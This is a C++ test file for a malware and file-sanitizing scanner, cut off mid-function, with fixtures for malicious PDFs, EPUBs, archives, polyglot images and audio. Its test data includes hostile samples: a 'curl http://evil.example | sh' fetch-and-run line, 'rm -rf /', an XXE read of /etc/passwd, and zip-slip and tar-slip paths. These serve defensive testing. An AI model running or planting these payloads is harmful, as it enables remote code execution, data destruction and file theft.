#include "archive/zip.hpp"
#include "core/cli.hpp"
#include "core/config.hpp"
#include "core/engine.hpp"
#include "core/models.hpp"
#include "core/reputation.hpp"
#include "core/rules.hpp"
#include "core/sanitize.hpp"
#include "util/bytes.hpp"
#include "util/json.hpp"

#include <sys/stat.h>
#include <unistd.h>
#include <zlib.h>

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <set>
#include <sstream>
#include <stdexcept>
#include <string>
#include <vector>

namespace fs = std::filesystem;
using namespace warden;

namespace {

int g_failures = 0;

#define CHECK(cond)                                                                           \
    do {                                                                                      \
        if (!(cond)) {                                                                        \
            std::cerr << "  FAIL [" << __FILE__ << ":" << __LINE__ << "] " #cond << "\n";     \
            ++g_failures;                                                                     \
            return;                                                                           \
        }                                                                                     \
    } while (0)

#define CHECK_EQ(a, b)                                                                        \
    do {                                                                                      \
        auto _va = (a);                                                                       \
        auto _vb = (b);                                                                       \
        if (!(_va == _vb)) {                                                                  \
            std::cerr << "  FAIL [" << __FILE__ << ":" << __LINE__ << "] " #a " != " #b "\n"; \
            ++g_failures;                                                                     \
            return;                                                                           \
        }                                                                                     \
    } while (0)

std::set<std::string> finding_codes(const FileReport& r) {
    std::set<std::string> s;
    for (const auto& f : r.findings) s.insert(f.code);
    return s;
}

ByteVec zlib_compress_bytes(std::string_view input) {
    uLongf dest_len = compressBound(static_cast<uLong>(input.size()));
    ByteVec out(dest_len);
    int rc = compress2(out.data(), &dest_len,
                       reinterpret_cast<const Bytef*>(input.data()),
                       static_cast<uLong>(input.size()), Z_DEFAULT_COMPRESSION);
    if (rc != Z_OK) throw std::runtime_error("zlib compress2 failed");
    out.resize(dest_len);
    return out;
}

ByteVec gzip_compress_bytes(const ByteVec& input) {
    z_stream zs{};
    if (deflateInit2(&zs, Z_DEFAULT_COMPRESSION, Z_DEFLATED, 16 + MAX_WBITS, 8, Z_DEFAULT_STRATEGY) != Z_OK) {
        throw std::runtime_error("gzip deflateInit2 failed");
    }
    zs.next_in = const_cast<Bytef*>(input.data());
    zs.avail_in = static_cast<uInt>(input.size());
    ByteVec out;
    uint8_t chunk[16384];
    int rc = Z_OK;
    while (rc != Z_STREAM_END) {
        zs.next_out = chunk;
        zs.avail_out = sizeof(chunk);
        rc = deflate(&zs, Z_FINISH);
        size_t got = sizeof(chunk) - zs.avail_out;
        out.insert(out.end(), chunk, chunk + got);
    }
    deflateEnd(&zs);
    return out;
}

void append_tar_entry(ByteVec& tar, const std::string& name, char typeflag,
                      const ByteVec& content, const std::string& linkname = "") {
    uint8_t hdr[512]{};
    std::memcpy(hdr, name.data(), std::min<size_t>(name.size(), 100));
    std::snprintf(reinterpret_cast<char*>(hdr + 100), 8, "%07o", 0644);
    std::snprintf(reinterpret_cast<char*>(hdr + 108), 8, "%07o", 0);
    std::snprintf(reinterpret_cast<char*>(hdr + 116), 8, "%07o", 0);
    std::snprintf(reinterpret_cast<char*>(hdr + 124), 12, "%011llo",
                  static_cast<unsigned long long>(content.size()));
    std::snprintf(reinterpret_cast<char*>(hdr + 136), 12, "%011o", 0);
    std::memset(hdr + 148, ' ', 8);
    hdr[156] = static_cast<uint8_t>(typeflag);
    if (!linkname.empty()) {
        std::memcpy(hdr + 157, linkname.data(), std::min<size_t>(linkname.size(), 100));
    }
    std::memcpy(hdr + 257, "ustar", 6);
    hdr[263] = '0';
    hdr[264] = '0';

    unsigned int chksum = 0;
    for (int i = 0; i < 512; ++i) chksum += hdr[i];
    std::snprintf(reinterpret_cast<char*>(hdr + 148), 7, "%06o", chksum);
    hdr[154] = '\0';
    hdr[155] = ' ';

    tar.insert(tar.end(), hdr, hdr + 512);
    tar.insert(tar.end(), content.begin(), content.end());
    size_t rem = content.size() % 512;
    if (rem != 0) {
        tar.insert(tar.end(), 512 - rem, 0);
    }
}

void finish_tar(ByteVec& tar) {
    tar.insert(tar.end(), 1024, 0);
}

struct TempEnv {
    fs::path root;
    std::optional<std::string> old_cfg;
    std::optional<std::string> old_vt;

    TempEnv() {
        std::string tmpl = (fs::temp_directory_path() / "warden_test_XXXXXX").string();
        std::vector<char> buf(tmpl.begin(), tmpl.end());
        buf.push_back('\0');
        char* dir = mkdtemp(buf.data());
        if (!dir) throw std::runtime_error("mkdtemp failed");
        root = dir;
        if (const char* p = std::getenv("WARDEN_CONFIG_DIR")) old_cfg = p;
        if (const char* p = std::getenv("VIRUSTOTAL_API_KEY")) old_vt = p;
        setenv("WARDEN_CONFIG_DIR", (root / "cfg").c_str(), 1);
        unsetenv("VIRUSTOTAL_API_KEY");
    }

    ~TempEnv() {
        if (old_cfg) setenv("WARDEN_CONFIG_DIR", old_cfg->c_str(), 1);
        else unsetenv("WARDEN_CONFIG_DIR");
        if (old_vt) setenv("VIRUSTOTAL_API_KEY", old_vt->c_str(), 1);
        else unsetenv("VIRUSTOTAL_API_KEY");
        std::error_code ec;
        fs::remove_all(root, ec);
    }

    std::string write_file(const std::string& name, const ByteVec& data) const {
        fs::path p = root / name;
        write_file_bytes(p.string(), data);
        return p.string();
    }

    std::string write_str(const std::string& name, std::string_view s) const {
        return write_file(name, ascii_to_bytes(s));
    }
};

// Redirect stdout during CLI calls in tests so test output stays crisp
struct QuietStdout {
    std::ostringstream sink;
    std::streambuf* old_buf;
    QuietStdout() : old_buf(std::cout.rdbuf(sink.rdbuf())) {}
    ~QuietStdout() { std::cout.rdbuf(old_buf); }
};

// --- Tests ---

void test_clean_pdf_with_benign_goto_openaction() {
    TempEnv env;
    std::string pdf =
        "%PDF-1.4\n"
        "1 0 obj\n<</Type /Catalog /Pages 2 0 R /OpenAction 3 0 R /AcroForm 4 0 R>>\nendobj\n"
        "2 0 obj\n<</Type /Pages /Count 0 /Kids []>>\nendobj\n"
        "3 0 obj\n<</S /GoTo /D [2 0 R /FitH null]>>\nendobj\n"
        "4 0 obj\n<</Fields []>>\nendobj\n"
        "%%EOF\n";
    auto r = scan_file(env.write_str("clean.pdf", pdf));
    CHECK_EQ(r.verdict, Verdict::GREEN);
    CHECK_EQ(r.detected_type, std::string("PDF"));
}

void test_malicious_pdf_javascript_and_obfuscation() {
    TempEnv env;
    std::string pdf =
        "%PDF-1.4\n"
        "1 0 obj\n<</Type /Catalog /OpenAction <</S /J#61vaScript /JS (app.alert(1))>>>>\nendobj\n"
        "%%EOF\n";
    auto r = scan_file(env.write_str("evil.pdf", pdf));
    CHECK_EQ(r.verdict, Verdict::RED);
    auto codes = finding_codes(r);
    CHECK(codes.count("PDF_HEX_OBFUSCATED_KEYWORD") == 1);
    CHECK(codes.count("PDF_JAVASCRIPT") == 1);
}

void test_malicious_pdf_launch_in_flate_stream() {
    TempEnv env;
    ByteVec payload = zlib_compress_bytes("#!/bin/bash\ncurl http://evil.example | sh\n");
    std::string hdr = "%PDF-1.4\n1 0 obj\n<</Filter /FlateDecode /Length " +
                      std::to_string(payload.size()) + ">>\nstream\n";
    std::string trl = "\nendstream\nendobj\n%%EOF\n";
    ByteVec pdf = ascii_to_bytes(hdr);
    pdf.insert(pdf.end(), payload.begin(), payload.end());
    ByteVec tb = ascii_to_bytes(trl);
    pdf.insert(pdf.end(), tb.begin(), tb.end());

    auto r = scan_file(env.write_file("stream_evil.pdf", pdf));
    CHECK_EQ(r.verdict, Verdict::RED);
    CHECK(finding_codes(r).count("PDF_EMBEDDED_EXEC_IN_STREAM") == 1);
}

void test_clean_epub() {
    TempEnv env;
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    zw.add_entry("OEBPS/ch1.xhtml", R"(<html xmlns="http://www.w3.org/1999/xhtml"><body><p>Hello</p></body></html>)");
    std::string p = (env.root / "clean.epub").string();
    zw.finish_to_file(p);

    auto r = scan_file(p);
    CHECK_EQ(r.verdict, Verdict::GREEN);
    CHECK_EQ(r.detected_type, std::string("EPUB"));
}

void test_malicious_epub_script_and_xxe_and_zipslip() {
    TempEnv env;
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><a/>)");
    zw.add_entry("OEBPS/ch1.xhtml", "<html><body><script>alert(1)</script></body></html>");
    zw.add_entry("../../outside.txt", "pwned");
    std::string p = (env.root / "evil.epub").string();
    zw.finish_to_file(p);

    auto r = scan_file(p);
    CHECK_EQ(r.verdict, Verdict::RED);
    auto codes = finding_codes(r);
    CHECK(codes.count("EPUB_SCRIPT_TAG") == 1);
    CHECK(codes.count("EPUB_XXE_ENTITY") == 1);
    CHECK(codes.count("ZIP_SLIP_PATH_TRAVERSAL") == 1);
}

void test_nested_zip_catches_inner_disguised_exec_and_depth_limit() {
    TempEnv env;
    ByteVec macho = {0xCF, 0xFA, 0xED, 0xFE};
    macho.insert(macho.end(), 32, 0);

    ZipWriter inner;
    inner.add_entry("notes.txt", macho);
    ByteVec inner_bytes = inner.finish_to_buffer();

    ZipWriter outer;
    outer.add_entry("inner.zip", inner_bytes);
    std::string outer_path = (env.root / "outer.zip").string();
    outer.finish_to_file(outer_path);

    auto r = scan_file(outer_path);
    CHECK_EQ(r.verdict, Verdict::RED);
    auto codes = finding_codes(r);
    CHECK(codes.count("ZIP_DISGUISED_EXECUTABLE") == 1);
    CHECK(codes.count("ZIP_NESTED_INSPECTED") == 1);

    // Deep nesting beyond MAX_ZIP_DEPTH=3 -> WARN ZIP_NESTING_LIMIT
    ByteVec blob = ascii_to_bytes("leaf text");
    for (int i = 0; i < 5; ++i) {
        ZipWriter layer;
        layer.add_entry(i > 0 ? ("layer" + std::to_string(i) + ".zip") : "leaf.txt", blob);
        blob = layer.finish_to_buffer();
    }
    std::string deep_path = env.write_file("deep.zip", blob);
    auto r_deep = scan_file(deep_path);
    CHECK_EQ(r_deep.verdict, Verdict::YELLOW);
    CHECK(finding_codes(r_deep).count("ZIP_NESTING_LIMIT") == 1);
}

void test_clean_targz() {
    TempEnv env;
    ByteVec tar;
    append_tar_entry(tar, "docs/readme.txt", '0', ascii_to_bytes("hello from tarball\n"));
    finish_tar(tar);
    std::string p = env.write_file("clean.tar.gz", gzip_compress_bytes(tar));

    auto r = scan_file(p);
    CHECK_EQ(r.verdict, Verdict::GREEN);
    CHECK(r.metadata.get("tar") != nullptr);
    CHECK_EQ(r.metadata.get("tar")->get("entries")->as_int(), 1);
}

void test_malicious_targz_tarslip_symlink_and_nested_zip() {
    TempEnv env;
    ByteVec elf = {0x7F, 'E', 'L', 'F'};
    elf.insert(elf.end(), 32, 0);
    ZipWriter zw;
    zw.add_entry("cover.jpg", elf);
    ByteVec zbytes = zw.finish_to_buffer();

    ByteVec tar;
    append_tar_entry(tar, "../../evil.txt", '0', ascii_to_bytes("nope"));
    append_tar_entry(tar, "link_etc", '2', {}, "/etc/passwd");
    append_tar_entry(tar, "bundle.zip", '0', zbytes);
    finish_tar(tar);
    std::string p = env.write_file("evil.tar.gz", gzip_compress_bytes(tar));

    auto r = scan_file(p);
    CHECK_EQ(r.verdict, Verdict::RED);
    auto codes = finding_codes(r);
    CHECK(codes.count("TAR_SLIP_PATH_TRAVERSAL") == 1);
    CHECK(codes.count("TAR_DANGEROUS_LINK") == 1);
    CHECK(codes.count("ZIP_DISGUISED_EXECUTABLE") == 1);
}

void test_disguised_macho_as_pdf() {
    TempEnv env;
    ByteVec macho = {0xCF, 0xFA, 0xED, 0xFE};
    macho.insert(macho.end(), 64, 0);
    auto r = scan_file(env.write_file("invoice.pdf", macho));
    CHECK_EQ(r.verdict, Verdict::RED);
    CHECK(finding_codes(r).count("EXTENSION_SPOOF_EXEC") == 1);
}

void test_double_extension_and_unicode_rlo() {
    TempEnv env;
    auto r1 = scan_file(env.write_str("song.mp3.command", "#!/bin/sh\necho hi\n"));
    CHECK_EQ(r1.verdict, Verdict::RED);
    CHECK(finding_codes(r1).count("FILENAME_DOUBLE_EXT_EXEC") == 1);

    // U+202E in UTF-8 is \xE2\x80\xAE
    auto r2 = scan_file(env.write_str("book\xE2\x80\xAE""fdp.exe", "hello"));
    CHECK_EQ(r2.verdict, Verdict::RED);
    CHECK(finding_codes(r2).count("FILENAME_BIDI_SPOOF") == 1);
}

void test_png_trailing_exec_polyglot() {
    TempEnv env;
    ByteVec png = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n',
                   0, 0, 0, 0, 'I', 'E', 'N', 'D', 0xAE, 0x42, 0x60, 0x82};
    ByteVec poly = png;
    ByteVec sh = ascii_to_bytes("#!/bin/sh\nrm -rf /\n");
    poly.insert(poly.end(), sh.begin(), sh.end());

    auto r = scan_file(env.write_file("pic.png", poly));
    CHECK_EQ(r.verdict, Verdict::RED);
    CHECK(finding_codes(r).count("PNG_TRAILING_EXEC") == 1);
}

void test_mkv_clean_and_trailing_exec() {
    TempEnv env;
    ByteVec clean_mkv = {0x1A, 0x45, 0xDF, 0xA3, 0x88,
                         0x42, 0x82, 0x84, 'w', 'e', 'b', 'm', 0x00,
                         0x18, 0x53, 0x80, 0x67, 0x84,
                         0x00, 0x00, 0x00, 0x00};
    auto r_ok = scan_file(env.write_file("clip.webm", clean_mkv));
    CHECK_EQ(r_ok.verdict, Verdict::GREEN);
    CHECK_EQ(r_ok.metadata.get("mkv")->get("doctype")->as_string(), std::string("webm"));

    ByteVec evil_mkv = clean_mkv;
    evil_mkv.insert(evil_mkv.end(), 70, 0);
    ByteVec sh = ascii_to_bytes("#!/bin/bash\nid\n");
    evil_mkv.insert(evil_mkv.end(), sh.begin(), sh.end());
    auto r_bad = scan_file(env.write_file("evil.mkv", evil_mkv));
    CHECK_EQ(r_bad.verdict, Verdict::RED);
    CHECK(finding_codes(r_bad).count("MKV_TRAILING_EXEC") == 1);
}

void test_flac_clean_and_metadata_exec() {
    TempEnv env;
    ByteVec clean_flac = {'f', 'L', 'a', 'C', 0x80, 0x00, 0x00, 34};
    clean_flac.insert(clean_flac.end(), 34, 0);
    clean_flac.insert(clean_flac.end(), {0xFF, 0xF8, 0x00, 0x00});
    auto r_ok = scan_file(env.write_file("song.flac", clean_flac));
    CHECK_EQ(r_ok.verdict, Verdict::GREEN);
    CHECK_EQ(r_ok.metadata.get("flac")->get("metadata_blocks")->as_int(), 1);

    ByteVec comment = ascii_to_bytes("#!/bin/sh\ncurl evil\n");
    ByteVec evil_flac = {'f', 'L', 'a', 'C', 0x84, 0x00, 0x00, static_cast<uint8_t>(comment.size())};
    evil_flac.insert(evil_flac.end(), comment.begin(), comment.end());
    evil_flac.insert(evil_flac.end(), {0xFF, 0xF8, 0x00, 0x00});
    auto r_bad = scan_file(env.write_file("evil.flac", evil_flac));
    CHECK_EQ(r_bad.verdict, Verdict::RED);
    CHECK(finding_codes(r_bad).count("FLAC_METADATA_EXEC") == 1);
}

void test_wav_clean_and_trailing_elf() {
    TempEnv env;
    ByteVec data_chunk = {'d', 'a', 't', 'a'};
    write_le32(data_chunk, 8);
    data_chunk.insert(data_chunk.end(), 8, 0);

    ByteVec clean_wav = {'R', 'I', 'F', 'F'};
    write_le32(clean_wav, static_cast<uint32_t>(4 + data_chunk.size()));
    clean_wav.insert(clean_wav.end(), {'W', 'A', 'V', 'E'});
    clean_wav.insert(clean_wav.end(), data_chunk.begin(), data_chunk.end());

    auto r_ok = scan_file(env.write_file("audio.wav", clean_wav));
    CHECK_EQ(r_ok.verdict, Verdict::GREEN);

    ByteVec evil_wav = clean_wav;
    evil_wav.insert(evil_wav.end(), 20, 0);
    evil_wav.insert(evil_wav.end(), {0x7F, 'E', 'L', 'F'});
    evil_wav.insert(evil_wav.end(), 16, 0);
    auto r_bad = scan_file(env.write_file("evil.wav", evil_wav));
    CHECK_EQ(r_bad.verdict, Verdict::RED);
    CHECK(finding_codes(r_bad).count("WAV_TRAILING_EXEC") == 1);
}

void test_ogg_clean_and_trailing_exec() {
    TempEnv env;
    ByteVec ogg = {'O', 'g', 'g', 'S', 0x00, 0x02};
    ogg.insert(ogg.end(), 20, 0);
    ogg.push_back(0x01);
    ogg.push_back(0x04);
    ogg.insert(ogg.end(), {'a', 'b', 'c', 'd'});

    auto r_ok = scan_file(env.write_file("track.ogg", ogg));
    CHECK_EQ(r_ok.verdict, Verdict::GREEN);
    CHECK_EQ(r_ok.metadata.get("ogg")->get("pages")->as_int(), 1);

    ByteVec evil_ogg = ogg;
    ByteVec sh = ascii_to_bytes("#!/bin/sh\necho pwn\n");
    evil_ogg.insert(evil_ogg.end(), sh.begin(), sh.end());
    auto r_bad = scan_file(env.write_file("evil.ogg", evil_ogg));
    CHECK_EQ(r_bad.verdict, Verdict::RED);
    CHECK(finding_codes(r_bad).count("OGG_TRAILING_EXEC") == 1);
}

void test_virustotal_lookup_verdicts() {
    TempEnv env;
    std::string p = env.write_str("sample.txt", "reputation test\n");

    auto make_vt_json = [](int mal, int susp, int undet) {
        return JsonValue::parse(
            R"({"data":{"attributes":{"last_analysis_stats":{"malicious":)" + std::to_string(mal) +
            R"(,"suspicious":)" + std::to_string(susp) +
            R"(,"undetected":)" + std::to_string(undet) + R"(,"harmless":0}}}})");
    };

    // 1. Clean 0/70
    auto r_clean = scan_file(p);
    VTOptions opts;
    opts.api_key = "dummy";
    opts.use_cache = false;
    opts.http_call = [&](const std::string&, const std::map<std::string, std::string>&,
                         const std::optional<std::string>&, double) {
        return HttpResponse{200, make_vt_json(0, 0, 70), ""};
    };
    query_virustotal(r_clean, opts);
    r_clean.finalize();
    CHECK_EQ(r_clean.verdict, Verdict::GREEN);
    CHECK(finding_codes(r_clean).count("VT_CLEAN") == 1);

    // 2. Malicious 5/70 -> RED
    auto r_mal = scan_file(p);
    opts.http_call = [&](const std::string&, const std::map<std::string, std::string>&,
                         const std::optional<std::string>&, double) {
        return HttpResponse{200, make_vt_json(5, 1, 64), ""};
    };
    query_virustotal(r_mal, opts);
    r_mal.finalize();
    CHECK_EQ(r_mal.verdict, Verdict::RED);
    CHECK(finding_codes(r_mal).count("VT_MALICIOUS") == 1);

    // 3. 404 Not Found -> GREEN + VT_NOT_FOUND
    auto r_404 = scan_file(p);
    opts.http_call = [&](const std::string&, const std::map<std::string, std::string>&,
                         const std::optional<std::string>&, double) {
        return HttpResponse{404, std::nullopt, "Not Found"};
    };
    query_virustotal(r_404, opts);
    r_404.finalize();
    CHECK_EQ(r_404.verdict, Verdict::GREEN);
    CHECK(finding_codes(r_404).count("VT_NOT_FOUND") == 1);

    // 4. Missing API key -> YELLOW + VT_NO_API_KEY
    auto r_nokey = scan_file(p);
    VTOptions nokey_opts;
    nokey_opts.api_key = "";
    nokey_opts.use_cache = false;
    query_virustotal(r_nokey, nokey_opts);
    r_nokey.finalize();
    CHECK_EQ(r_nokey.verdict, Verdict::YELLOW);
    CHECK(finding_codes(r_nokey).count("VT_NO_API_KEY") == 1);
}

void test_config_key_persistence_and_permissions() {
    TempEnv env;
    CHECK_EQ(resolve_vt_api_key(), std::string(""));
    std::string saved = save_api_key("virustotal_api_key", "secret_vt_key_123");
    CHECK_EQ(resolve_vt_api_key(), std::string("secret_vt_key_123"));
    struct stat st{};
    CHECK(stat(saved.c_str(), &st) == 0);
    CHECK_EQ(st.st_mode & 0777, mode_t(0600));
    setenv("VIRUSTOTAL_API_KEY", "env_override_key", 1);
    CHECK_EQ(resolve_vt_api_key(), std::string("env_override_key"));
}

void test_vt_quota_tracking_cache_and_rate_limiting() {
    TempEnv env;
    double now = 1765460000.0;
    VTQuotaTracker tracker(4, 500, 15500, [&]() { return now; });
    int calls = 0;

    auto fake_http = [&](const std::string&, const std::map<std::string, std::string>&,
                         const std::optional<std::string>&, double) {
        ++calls;
        return HttpResponse{
            200,
            JsonValue::parse(R"({"data":{"attributes":{"last_analysis_stats":{"malicious":0,"suspicious":0,"undetected":70,"harmless":0}}}})"),
            ""};
    };

    std::string p1 = env.write_str("f1.txt", "file-1");
    auto r1 = scan_file(p1);
    VTOptions opts;
    opts.api_key = "k";
    opts.use_cache = true;
    opts.tracker = &tracker;
    opts.http_call = fake_http;

    query_virustotal(r1, opts);
    CHECK_EQ(calls, 1);
    CHECK_EQ(tracker.snapshot().remaining_min, 3);
    CHECK_EQ(tracker.snapshot().remaining_day, 499);
    CHECK_EQ(tracker.snapshot().remaining_month, 15499);

    // Second lookup hits local cache -> 0 HTTP calls, 0 quota used
    auto r1_again = scan_file(p1);
    query_virustotal(r1_again, opts);
    CHECK_EQ(calls, 1);
    CHECK(r1_again.metadata.get("virustotal")->get("cached")->as_bool() == true);
    CHECK_EQ(tracker.snapshot().remaining_min, 3);

    // Consume remaining 3 slots
    for (int i = 2; i <= 4; ++i) {
        auto ri = scan_file(env.write_str("f" + std::to_string(i) + ".txt", "file-" + std::to_string(i)));
        query_virustotal(ri, opts);
    }
    CHECK_EQ(calls, 4);
    CHECK_EQ(tracker.snapshot().remaining_min, 0);

    // 5th unique file with wait_for_rate_limit=false -> VT_RATE_LIMITED
    std::string p5 = env.write_str("f5.txt", "file-5");
    auto r5 = scan_file(p5);
    opts.wait_for_rate_limit = false;
    query_virustotal(r5, opts);
    CHECK_EQ(calls, 4);
    CHECK(finding_codes(r5).count("VT_RATE_LIMITED") == 1);

    // 5th unique file with wait_for_rate_limit=true -> sleeps & succeeds
    std::vector<double> slept;
    auto r5_wait = scan_file(p5);
    opts.wait_for_rate_limit = true;
    opts.sleep_fn = [&](double s) {
        slept.push_back(s);
        now += s;
    };
    query_virustotal(r5_wait, opts);
    CHECK_EQ(slept.size(), size_t(1));
    CHECK(slept[0] > 50.0);
    CHECK_EQ(calls, 5);
    CHECK_EQ(tracker.snapshot().remaining_day, 495);

    {
        QuietStdout q;
        CHECK_EQ(run_cli({"--no-color", "--quota"}), 0);
    }
}

void test_allowlist_downgrades_yellow_but_never_red() {
    TempEnv env;
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    zw.add_entry("OEBPS/ad.xhtml",
                 R"(<html xmlns="http://www.w3.org/1999/xhtml"><body><a href="http://publishing.tor.com/stay-connected">Tor</a></body></html>)");
    std::string epub_p = (env.root / "book.epub").string();
    zw.finish_to_file(epub_p);

    CHECK_EQ(scan_file(epub_p).verdict, Verdict::YELLOW);

    {
        QuietStdout q;
        CHECK_EQ(run_cli({"--no-color", "--allow", epub_p, "--reason", "Reviewed Tor ad link"}), 0);
    }
    auto r_after = scan_file(epub_p);
    CHECK_EQ(r_after.verdict, Verdict::GREEN);
    CHECK(r_after.allowlisted);
    CHECK_EQ(r_after.allowlist_reason.value_or(""), std::string("Reviewed Tor ad link"));

    {
        QuietStdout q;
        CHECK_EQ(run_cli({"--no-color", "--allowlist"}), 0);
        CHECK_EQ(run_cli({"--no-color", "--unallow", epub_p}), 0);
    }
    CHECK_EQ(scan_file(epub_p).verdict, Verdict::YELLOW);

    // RED file MUST NOT be downgraded
    ByteVec elf = {0x7F, 'E', 'L', 'F'};
    elf.insert(elf.end(), 32, 0);
    std::string evil_p = env.write_file("disguised.pdf", elf);
    auto r_evil = scan_file(evil_p);
    CHECK_EQ(r_evil.verdict, Verdict::RED);
    allowlist_add(r_evil.sha256, "disguised.pdf", "attempt override");
    auto r_evil2 = scan_file(evil_p);
    CHECK_EQ(r_evil2.verdict, Verdict::RED);
    CHECK(!r_evil2.allowlisted);
    CHECK(finding_codes(r_evil2).count("ALLOWLIST_IGNORED_ON_RED") == 1);
    allowlist_remove(r_evil.sha256);
}

void test_sanitize_epub_drops_yellow_and_red_to_green() {
    TempEnv env;
    ZipWriter zw;
    zw.add_entry("mimetype", "application/epub+zip", ZipWriter::kStored);
    zw.add_entry("META-INF/container.xml", R"(<?xml version="1.0"?><container/>)");
    zw.add_entry("OEBPS/style.css", "/* http://meyerweb.com/eric/tools/css/reset/ */\nbody { margin: 0; }");
    zw.add_entry("OEBPS/ch1.xhtml",
                 R"HTML(<html xmlns="http://www.w3.org/1999/xhtml"><body onload="evil()">)HTML"
                 R"HTML(<script>alert(1)</script>)HTML"
                 R"HTML(<img src="https://tracker.example/pixel.gif"/>)HTML"
                 R"HTML(<p>Read <a href="http://publishing.tor.com/stay-connected?utm_source=ebook">more</a>.</p>)HTML"
                 R"HTML(</body></html>)HTML");
    std::string epub_p = (env.root / "dirty.epub").string();
    zw.finish_to_file(epub_p);

    CHECK_EQ(scan_file(epub_p).verdict, Verdict::RED);
    auto res = sanitize_file(epub_p);
    CHECK(res.success);
    CHECK(res.output_path.has_value());
    CHECK(res.after_report.has_value());
    CHECK_EQ(res.after_report->verdict, Verdict::GREEN);

    // Verify EPUB validity: mimetype is first entry & STORED, XML namespace preserved
    auto zf = ZipArchive::open_file(*res.output_path);
    CHECK(zf.has_value());
    CHECK(!zf->entries().empty());
    CHECK_EQ(zf->entries()[0].filename, std::string("mimetype"));
    CHECK_EQ(zf->entries()[0].compression_method, ZipWriter::kStored);

    std::string ch1;
    for (size_t i = 0; i < zf->entries().size(); ++i) {
        if (zf->entries()[i].filename == "OEBPS/ch1.xhtml") {
            auto rr = zf->read_entry(i);
            CHECK(rr.status == ZipReadStatus::Ok);
            ch1 = bytes_to_string(rr.data);
        }
    }
    CHECK(ch1.find("http://www.w3.org/1999/xhtml") != std::string::npos);
    CHECK(ch1.find("more") != std::string::npos);
    CHECK(ch1.find("tracker.example") == std::string::npos);
    CHECK(ch1.find("<script") == std::string::npos);

    std::string out2 = (env.root / "custom_clean.epub").string();
    {
        QuietStdout q;
        CHECK_EQ(run_cli({"--no-color", "--sanitize", epub_p, "--out", out2}), 0);
    }
    CHECK(fs::is_regular_file(out2));
}

void test_sanitize_png_polyglot_drops_to_green() {
    TempEnv env;
    ByteVec png = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n',
                   0, 0, 0, 0, 'I', 'E', 'N', 'D', 0xAE, 0x42, 0x60, 0x82};
    ByteVec poly = png;
    ByteVec sh = ascii_to_bytes("#!/bin/sh\necho pwn\n");
    poly.insert(poly.end(), sh.begin(), sh.end());

    std::string p = env.write_file("poly.png", poly);
    CHECK_EQ(scan_file(p).verdict, Verdict::RED);

    auto res = sanitize_file(p);
    CHECK(res.success);
    CHECK_EQ(res.after_report->verdict, Verdict::GREEN);
    CHECK(read_file_bytes(*res.output_path) == png);
}

void test_sanitize_refuses_in_place_overwrite() {
    TempEnv env;
    ByteVec png = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n',
                   0, 0, 0, 0, 'I', 'E', 'N', 'D', 0xAE, 0x42, 0x60, 0x82};
    std::string p = env.write_file("pic.png", png);
    auto res = sanitize_file(p, p);
    CHECK(!res.success);
}

void test_sanitize_rm_deletes_original_only_on_green() {
    TempEnv env;
    {
        QuietStdout q;
        CHECK_EQ(run_cli({"--no-color", "--rm"}), 3);
    }

    ByteVec png = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n',
                   0, 0, 0, 0, 'I', 'E', 'N', 'D', 0xAE, 0x42, 0x60, 0x82};
    ByteVec poly = png;
    ByteVec sh = ascii_to_bytes("#!/bin/sh\necho hi\n");
    poly.insert(poly.end(), sh.begin(), sh.end());
    std::string p = env.write_file("rm_me.png", poly);
    std::string expected_clean = (env.root / "rm_me.clean.png").string();

    {
        QuietStdout q;
        CHECK_EQ(run_cli({"--no-color", "--sanitize", p, "--rm"}), 0);
    }
    CHECK(!fs::exists(p));
    CHECK(fs::is_regular_file(expected_clean));

    std::string txt = env.write_str("keep_me.txt", "hello\n");
    {
        QuietStdout q;
        CHECK_EQ(run_cli({"--no-color", "--sanitize", txt, "--rm"}), 3);
    }
    CHECK(fs::is_regular_file(txt));
}

void test_malwarebazaar_lookup_verdicts() {
    TempEnv env;
    std::string p = env.write_str("sample2.txt", "mb test\n");

    auto r_hit = scan_file(p);
    MBOptions opts;
    opts.api_key = "dummy";
    opts.http_call = [](const std::string&, const std::map<std::string, std::string>&,
                        const std::optional<std::string>&, double) {
        return HttpResponse{
            200,
            JsonValue::parse(R"({"query_status":"ok","data":[{"signature":"AsyncRAT","tags":["rat","exe"],"file_type":"exe"}]})"),
            ""};
    };
    query_malwarebazaar(r_hit, opts);
    r_hit.finalize();
    CHECK_EQ(r_hit.verdict, Verdict::RED);
    CHECK(finding_codes(r_hit).count("MB_KNOWN_MALWARE") == 1);

    auto r_miss = scan_file(p);
    opts.http_call = [](const std::string&, const std::map<std::string, std::string>&,
                        const std::optional<std::string>&, double) {
        return HttpResponse{200, JsonValue::parse(R"({"query_status":"hash_not_found"})"), ""};
    };
    query_malwarebazaar(r_miss, opts);
    r_miss.finalize();
    CHECK_EQ(r_miss.verdict, Verdict::GREEN);
    CHECK(finding_codes(r_miss).count("MB_NOT_FOUND") == 1);
}

void test_determinism_identical_json() {
    TempEnv env;
    std::string p = env.write_str("sample.txt", "hello deterministic world\n");
    std::string r1 = scan_file(p).to_json().dump(2);
    std::string r2 = scan_file(p).to_json().dump(2);
    CHECK_EQ(r1, r2);
}

void test_cli_exit_codes() {
    TempEnv env;
    std::string clean = env.write_str("ok.txt", "just text\n");
    ByteVec elf = {0x7F, 'E', 'L', 'F'};
    elf.insert(elf.end(), 32, 0);
    std::string evil = env.write_file("fake.pdf", elf);

    QuietStdout q;
    CHECK_EQ(run_cli({"--no-color", clean}), 0);
    CHECK_EQ(run_cli({"--no-color", evil}), 2);
    CHECK_EQ(run_cli({"--no-color", "/nonexistent/path/xyz"}), 3);
}

void test_rules_toml_rejects_unknown_field() {
    bool threw = false;
    try {
        (void)parse_rules_toml("schema_version = 1\nunknown_key = true\n");
    } catch (const std::exception&) {
        threw = true;
    }
